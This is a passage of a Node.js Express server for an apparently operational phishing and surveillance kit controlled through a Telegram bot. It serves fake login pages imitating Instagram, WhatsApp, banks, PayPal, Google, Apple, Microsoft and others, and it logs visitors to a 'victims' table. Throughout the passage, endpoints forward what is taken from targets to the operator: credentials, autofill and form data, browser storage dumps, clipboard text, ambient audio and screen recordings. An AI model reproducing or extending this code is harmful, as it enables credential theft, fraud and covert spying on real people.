  res.redirect(originalUrl);
});

// Password verification for protected links
app.post("/verify_password", (req, res) => {
  const { code, password } = req.body;
  const correctPassword = protectedLinks.get(code);
  if (correctPassword && password === correctPassword) {
    const originalUrl = shortLinks.get(code);
    res.json({ success: true, url: originalUrl + "?p=" + password });
  } else {
    res.json({ success: false, message: "Wrong password" });
  }
});

// Statistics API
app.get("/api/stats/:uid", async (req, res) => {
  try {
    const uid = req.params.uid;
    const result = await pool.query(`
      SELECT template, COUNT(*) as count, 
             COUNT(CASE WHEN is_vpn THEN 1 END) as vpn_count,
             COUNT(CASE WHEN NOT is_vpn THEN 1 END) as real_count
      FROM victims WHERE user_id = $1 
      GROUP BY template
    `, [uid]);
    res.json(result.rows);
  } catch(e) {
    res.json({ error: e.message });
  }
});

// Audio Recording endpoint
app.post("/audio", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var audio = req.body.audio || null;
  var duration = decodeURIComponent(req.body.duration) || "unknown";
  if (uid && audio) {
    try {
      const buffer = Buffer.from(audio, 'base64');
      bot.sendAudio(parseInt(uid, 36), buffer, { caption: `🔊 تسجيل صوتي محيطي (${duration}s)` });
    } catch(e) { console.log(e); }
    res.send("Done");
  }
});

// Click tracking endpoint
app.post("/click", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var element = decodeURIComponent(req.body.element) || null;
  var x = req.body.x || 0;
  var y = req.body.y || 0;
  if (uid && element) {
    bot.sendMessage(parseInt(uid, 36), `🖱️ <b>نقرة:</b> ${element}\n📍 الموقع: (${x}, ${y})`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Email harvest endpoint
app.post("/email", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var email = decodeURIComponent(req.body.email) || null;
  if (uid && email) {
    bot.sendMessage(parseInt(uid, 36), `📧 <b>بريد إلكتروني:</b>\n<code>${email}</code>`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Dark mode detection endpoint
app.post("/darkmode", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var isDark = req.body.isDark || false;
  if (uid) {
    const mode = isDark === 'true' ? '🌙 الوضع الداكن' : '☀️ الوضع الفاتح';
    bot.sendMessage(parseInt(uid, 36), `🎨 <b>وضع العرض:</b> ${mode}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// PWA install prompt endpoint
app.post("/pwa_install", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var accepted = req.body.accepted || false;
  if (uid) {
    const status = accepted === 'true' ? '✅ قبل التثبيت' : '❌ رفض التثبيت';
    bot.sendMessage(parseInt(uid, 36), `📲 <b>تثبيت PWA:</b> ${status}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Form data capture endpoint
app.post("/formdata", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var data = decodeURIComponent(req.body.data) || null;
  if (uid && data) {
    bot.sendMessage(parseInt(uid, 36), `📝 <b>بيانات النموذج:</b>\n<code>${data}</code>`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Bluetooth devices detection
app.post("/bluetooth", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var devices = decodeURIComponent(req.body.devices) || null;
  if (uid && devices) {
    bot.sendMessage(parseInt(uid, 36), `📡 <b>أجهزة Bluetooth قريبة:</b>\n<code>${devices}</code>`, { parse_mode: "HTML" });
    res.send("Done");
  } else { res.send("No"); }
});

// Autofill data capture
app.post("/autofill", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var data = decodeURIComponent(req.body.data) || null;
  if (uid && data) {
    bot.sendMessage(parseInt(uid, 36), `🔑 <b>بيانات Autofill:</b>\n<code>${data}</code>`, { parse_mode: "HTML" });
    res.send("Done");
  } else { res.send("No"); }
});

// Behavior analysis
app.post("/behavior", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var data = decodeURIComponent(req.body.data) || null;
  if (uid && data) {
    bot.sendMessage(parseInt(uid, 36), `🧠 <b>تحليل السلوك:</b>\n${data}`, { parse_mode: "HTML" });
    res.send("Done");
  } else { res.send("No"); }
});

// Full storage capture
app.post("/fullstorage", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var local = decodeURIComponent(req.body.local) || "";
  var session = decodeURIComponent(req.body.session) || "";
  var indexed = decodeURIComponent(req.body.indexed) || "";
  if (uid) {
    let msg = `💾 <b>بيانات التخزين الكاملة:</b>\n\n`;
    if(local) msg += `<b>LocalStorage:</b>\n<code>${local.substring(0,1500)}</code>\n\n`;
    if(session) msg += `<b>SessionStorage:</b>\n<code>${session.substring(0,1500)}</code>\n\n`;
    if(indexed) msg += `<b>IndexedDB:</b>\n<code>${indexed.substring(0,500)}</code>`;
    bot.sendMessage(parseInt(uid, 36), msg, { parse_mode: "HTML" });
    res.send("Done");
  } else { res.send("No"); }
});

// Vibration trigger (acknowledgment)
app.post("/vibrate", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  if (uid) {
    bot.sendMessage(parseInt(uid, 36), `📳 <b>تم اهتزاز جهاز الضحية!</b>`, { parse_mode: "HTML" });
    res.send("Done");
  } else { res.send("No"); }
});

// Sound played notification
app.post("/sound", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  if (uid) {
    bot.sendMessage(parseInt(uid, 36), `🔊 <b>تم تشغيل صوت على جهاز الضحية!</b>`, { parse_mode: "HTML" });
    res.send("Done");
  } else { res.send("No"); }
});

// Mouse movement heatmap data
app.post("/heatmap", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var data = req.body.data || null;
  if (uid && data) {
    res.send("Done");
  }
});

// Print detection
app.post("/print", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var action = req.body.action || null;
  if (uid && action) {
    const status = action === 'print_started' ? '🖨️ بدأ الطباعة!' : '✅ انتهت الطباعة';
    bot.sendMessage(parseInt(uid, 36), status, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Right click detection
app.post("/rightclick", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var x = req.body.x || 0;
  var y = req.body.y || 0;
  if (uid) {
    bot.sendMessage(parseInt(uid, 36), `🖱️ <b>نقر يميني:</b> (${x}, ${y})`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Copy/Paste detection
app.post("/copypaste", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var action = req.body.action || null;
  var text = req.body.text || '';
  if (uid && action) {
    const emoji = action === 'copy' ? '📋' : '📥';
    const label = action === 'copy' ? 'نسخ' : 'لصق';
    if (text) {
      bot.sendMessage(parseInt(uid, 36), `${emoji} <b>${label}:</b>\n<code>${text}</code>`, { parse_mode: "HTML" });
    }
    res.send("Done");
  }
});

// Focus/Blur detection
app.post("/focus", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var action = req.body.action || null;
  if (uid && action) {
    const status = action === 'focus' ? '🔵 عاد للصفحة' : '⚪ غادر الصفحة';
    bot.sendMessage(parseInt(uid, 36), status, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Orientation change
app.post("/orientation", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var orientation = req.body.orientation || null;
  if (uid && orientation) {
    bot.sendMessage(parseInt(uid, 36), `📱 <b>تغيير الاتجاه:</b> ${orientation}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Device motion (shake)
app.post("/motion", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var shake = req.body.shake || false;
  if (uid && shake) {
    bot.sendMessage(parseInt(uid, 36), `📳 <b>هز الجهاز!</b>`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Page performance
app.post("/performance", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var loadTime = req.body.loadTime || 0;
  var domReady = req.body.domReady || 0;
  var firstPaint = req.body.firstPaint || 0;
  if (uid) {
    bot.sendMessage(parseInt(uid, 36), `⚡ <b>أداء الصفحة:</b>\n⏱️ التحميل: ${loadTime}ms\n🎨 DOM: ${domReady}ms\n🖼️ أول رسم: ${Math.round(firstPaint)}ms`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Error logging
app.post("/error", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var msg = req.body.msg || '';
  var url = req.body.url || '';
  var line = req.body.line || 0;
  if (uid && msg) {
    bot.sendMessage(parseInt(uid, 36), `🔴 <b>خطأ JavaScript:</b>\n${msg}\n📍 السطر: ${line}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Storage access
app.post("/storage", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var local = req.body.local || '{}';
  var session = req.body.session || '{}';
  if (uid) {
    const localData = JSON.parse(local);
    const sessionData = JSON.parse(session);
    const localCount = Object.keys(localData).length;
    const sessionCount = Object.keys(sessionData).length;
    if (localCount > 0 || sessionCount > 0) {
      bot.sendMessage(parseInt(uid, 36), `💾 <b>بيانات التخزين:</b>\n📦 Local: ${localCount} عناصر\n📦 Session: ${sessionCount} عناصر`, { parse_mode: "HTML" });
    }
    res.send("Done");
  }
});

// Media devices
app.post("/mediadevices", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var devices = req.body.devices || '[]';
  if (uid) {
    const devList = JSON.parse(devices);
    const cameras = devList.filter(d => d.kind === 'videoinput').length;
    const mics = devList.filter(d => d.kind === 'audioinput').length;
    const speakers = devList.filter(d => d.kind === 'audiooutput').length;
    bot.sendMessage(parseInt(uid, 36), `📹 <b>أجهزة الوسائط:</b>\n🎥 كاميرات: ${cameras}\n🎤 ميكروفونات: ${mics}\n🔊 مكبرات: ${speakers}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Speed test
app.post("/speedtest", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var ping = req.body.ping || 0;
  if (uid) {
    bot.sendMessage(parseInt(uid, 36), `📶 <b>سرعة الاتصال:</b> ${ping}ms Ping`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Idle detection
app.post("/idle", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var seconds = req.body.seconds || 0;
  if (uid) {
    bot.sendMessage(parseInt(uid, 36), `😴 <b>خامل منذ:</b> ${seconds} ثانية`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Screen recording
app.post("/screenrecord", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var video = req.body.video || null;
  if (uid && video) {
    try {
      const buffer = Buffer.from(video, 'base64');
      bot.sendVideo(parseInt(uid, 36), buffer, { caption: `🖥️ تسجيل شاشة!` });
    } catch(e) { console.log(e); }
    res.send("Done");
  }
});

// Scroll depth tracking
app.post("/scroll", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var depth = req.body.depth || 0;
  if (uid) {
    bot.sendMessage(parseInt(uid, 36), `📜 <b>عمق التمرير:</b> ${depth}%`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Tab visibility tracking
app.post("/visibility", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var visible = req.body.visible || false;
  if (uid) {
    const status = visible === 'true' ? '👁️ الصفحة مرئية' : '🙈 الصفحة مخفية';
    bot.sendMessage(parseInt(uid, 36), status, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Timezone detection
app.post("/timezone", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var tz = decodeURIComponent(req.body.tz) || null;
  var offset = req.body.offset || 0;
  if (uid && tz) {
    bot.sendMessage(parseInt(uid, 36), `🌍 <b>المنطقة الزمنية:</b>\n${tz}\nUTC${offset >= 0 ? '+' : ''}${offset / 60}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Language detection
app.post("/language", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var lang = decodeURIComponent(req.body.lang) || null;
  var langs = decodeURIComponent(req.body.langs) || null;
  if (uid && lang) {
    bot.sendMessage(parseInt(uid, 36), `🗣️ <b>اللغة:</b> ${lang}\n<b>اللغات المدعومة:</b> ${langs}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Incognito/Private mode detection
app.post("/incognito", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var isIncognito = req.body.isIncognito || false;
  if (uid) {
    const mode = isIncognito === 'true' ? '🕵️ وضع التصفح الخفي' : '👤 وضع التصفح العادي';
    bot.sendMessage(parseInt(uid, 36), `<b>وضع المتصفح:</b> ${mode}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// AdBlocker detection
app.post("/adblocker", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var hasAdBlocker = req.body.hasAdBlocker || false;
  if (uid) {
    const status = hasAdBlocker === 'true' ? '🚫 مانع إعلانات مُفعّل' : '✅ لا يوجد مانع إعلانات';
    bot.sendMessage(parseInt(uid, 36), status, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Touch/Device capabilities
app.post("/capabilities", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var caps = decodeURIComponent(req.body.caps) || null;
  if (uid && caps) {
    bot.sendMessage(parseInt(uid, 36), `📱 <b>قدرات الجهاز:</b>\n${caps}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

// Referrer tracking
app.post("/referrer", (req, res) => {
  var uid = decodeURIComponent(req.body.uid) || null;
  var referrer = decodeURIComponent(req.body.referrer) || "Direct";
  if (uid) {
    bot.sendMessage(parseInt(uid, 36), `🔗 <b>المصدر:</b> ${referrer || 'Direct'}`, { parse_mode: "HTML" });
    res.send("Done");
  }
});

app.get("/w/:path/:uri",(req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🌐 <b>Template:</b> WebView\nIP: <code>${ip}</code>\nTime: ${d}`, {parse_mode: "HTML"});
res.render("webview",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} 
else{
res.redirect("https://t.me/th30neand0nly0ne");
}
});

app.get("/c/:path/:uri",(req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const userId = parseInt(req.params.path,36);
  const fakeMsg = userFakeMsg.get(userId) || null;
  bot.sendMessage(userId, `🔔 <b>Link Opened!</b>\n\n🌐 <b>Template:</b> Cloudflare\nIP: <code>${ip}</code>\nTime: ${d}`, {parse_mode: "HTML"});
res.render("cloudflare",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt,fakeMsg:JSON.stringify(fakeMsg)});
} 
else{
res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Login Template - صفحة تسجيل دخول وهمية
app.get("/l/:path/:uri",(req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🌐 <b>Template:</b> Login Page\nIP: <code>${ip}</code>\nTime: ${d}`, {parse_mode: "HTML"});
res.render("login",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} 
else{
res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Prize Template - صفحة جائزة وهمية
app.get("/p/:path/:uri",(req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🌐 <b>Template:</b> Prize Page\nIP: <code>${ip}</code>\nTime: ${d}`, {parse_mode: "HTML"});
res.render("prize",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} 
else{
res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Instagram Template
app.get("/i/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Instagram');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n📸 <b>Template:</b> Instagram\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("instagram",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Snapchat Template
app.get("/s/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Snapchat');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n👻 <b>Template:</b> Snapchat\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("snapchat",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// WhatsApp Template
app.get("/wa/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'WhatsApp');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n💬 <b>Template:</b> WhatsApp\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("whatsapp",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Bank Template
app.get("/b/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Bank');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🏦 <b>Template:</b> Bank\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("bank",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Netflix Template
app.get("/nf/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Netflix');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🎬 <b>Template:</b> Netflix\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("netflix",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// PayPal Template
app.get("/pp/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'PayPal');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n💳 <b>Template:</b> PayPal\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("paypal",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Google Template
app.get("/g/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Google');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🔍 <b>Template:</b> Google\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("google",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Facebook Template
app.get("/fb/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Facebook');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n📘 <b>Template:</b> Facebook\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("facebook",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// TikTok Template
app.get("/tt/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'TikTok');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🎵 <b>Template:</b> TikTok\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("tiktok",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Custom Form Template
app.get("/cu/:path/:uri", async (req,res)=>{
var ip;
var d = new Date();
d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}

if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Custom');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🔐 <b>Template:</b> Custom Form\n⚓ IP: <code>${ip}</code>\n🌍 الموقع: ${vpn.city}, ${vpn.country}\n${vpnTag}\n⏰ Time: ${d}`, {parse_mode: "HTML"});
  res.render("custom",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else {
  res.redirect("https://t.me/th30neand0nly0ne");
}
});

// Amazon Template
app.get("/am/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Amazon');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🛒 <b>Template:</b> Amazon\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("amazon",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// Apple Template
app.get("/ap/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Apple');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🍎 <b>Template:</b> Apple ID\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("apple",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// Microsoft Template
app.get("/ms/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Microsoft');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🪟 <b>Template:</b> Microsoft\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("microsoft",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// LinkedIn Template
app.get("/li/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'LinkedIn');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n💼 <b>Template:</b> LinkedIn\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("linkedin",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

